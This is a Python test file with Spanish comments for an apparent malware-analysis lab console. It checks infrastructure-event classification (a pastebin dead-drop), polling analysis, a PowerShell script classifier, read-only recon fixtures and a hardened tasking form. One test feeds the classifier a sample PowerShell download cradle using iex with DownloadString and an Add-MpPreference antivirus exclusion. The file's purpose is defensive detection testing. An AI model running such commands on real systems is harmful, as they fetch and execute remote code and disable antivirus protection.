from __future__ import annotations

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts" / "dynamic"))

import lab_console as console  # noqa: E402
import windate_analysis as windate  # noqa: E402


def test_infra_scan_dedupes_and_classifies():
    events = windate.scan_infra_events()
    assert len(events) > 50
    keys = [(e["ts"], e["kind"], e.get("client"), e["host"], e["path"]) for e in events]
    assert len(keys) == len(set(keys))  # snapshots del mismo log deduplicados
    summary = windate.workspace_summary(events)
    assert summary["chain_hits"] > 0
    deaddrop = [e for e in events if e["host"].startswith("pastebin.com") and e["kind"] == "http"]
    assert deaddrop and all(e["class"] == "dead-drop" for e in deaddrop)
    noise = [e for e in events if e["host"] == "ctldl.windowsupdate.com"]
    assert noise and all(e["class"] == "os-noise" for e in noise)


def test_polling_analysis_and_anomalies():
    events = windate.scan_infra_events()
    rows = windate.analyze_polling(events)
    assert rows
    token = next((r for r in rows if "FgUMQ9vE" in r["endpoint"]), None)
    assert token is not None and token["hits"] >= 1
    anomalies = windate.polling_anomalies(rows, events)
    assert isinstance(anomalies, list)
    # crl digicert ya no se reporta como endpoint desconocido (ruido OS)
    assert not any("digicert" in a for a in anomalies)


def test_script_classifier_flags_and_severity():
    evil = "iex (New-Object Net.WebClient).DownloadString('http://x')\nAdd-MpPreference -ExclusionPath C:\\x\n"
    analysis = windate.classify_script(evil)
    names = {f["name"] for f in analysis["flags"]}
    assert "download-cradle" in names
    assert "exec-iex" in names
    assert "av-evasion" in names
    assert analysis["worst"] == "crítico"
    benign_read = "Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' | Out-String\n"
    read_analysis = windate.classify_script(benign_read)
    read_names = {f["name"] for f in read_analysis["flags"]}
    assert "persistence-registry" not in read_names  # leer Run keys no es crear persistencia


def test_fixtures_are_read_only_observation():
    for fid in windate.fixture_ids():
        script = windate.FIXTURES[fid]["script"]
        analysis = windate.classify_script(script)
        names = {f["name"] for f in analysis["flags"]}
        assert "av-evasion" not in names
        assert "download-cradle" not in names
        assert "exec-iex" not in names or "Get-Process" in script
        assert "winrecon" in script  # escribe salida observacional en la ruta documentada


def test_windate_routes_render():
    client = console.app.test_client()
    panel = client.get("/windate")
    assert panel.status_code == 200
    assert "workspace de análisis histórico".encode("utf-8") in panel.data
    scripts = client.get("/windate/scripts")
    assert scripts.status_code == 200
    assert b"fixture-recon-procesos" in scripts.data
    view = client.get("/windate/script/fixture-recon-red")
    assert view.status_code == 200
    assert b"netstat" in view.data
    missing = client.get("/windate/script/nope")
    assert missing.status_code == 404


def test_diff_route_compares_and_reports_identity():
    client = console.app.test_client()
    diff = client.get("/windate/diff?a=fixture-recon-procesos&b=fixture-recon-red")
    assert diff.status_code == 200
    assert b"+++ " in diff.data or b"--- " in diff.data
    same = client.get("/windate/diff?a=fixture-recon-red&b=fixture-recon-red")
    assert "idénticos".encode("utf-8") in same.data


def test_tasking_no_longer_accepts_arbitrary_editor():
    client = console.app.test_client()
    page_html = client.get("/tasking").data
    assert b"textarea name=content" not in page_html  # editor arbitrario retirado
    assert b"WIN-013" in page_html
    # un POST con contenido arbitrario ya no tiene accion send
    resp = client.post("/tasking", data={
        "csrf": console.CSRF_TOKEN, "action": "send",
        "content": "iex evil", "confirm": "yes"})
    assert b"iex evil" not in resp.data or b"enviado" not in resp.data
    # fixture desconocido rechazado
    resp = client.post("/tasking", data={
        "csrf": console.CSRF_TOKEN, "action": "send_fixture",
        "fixture": "../recon", "confirm": "yes"})
    assert b"fixture desconocido" in resp.data
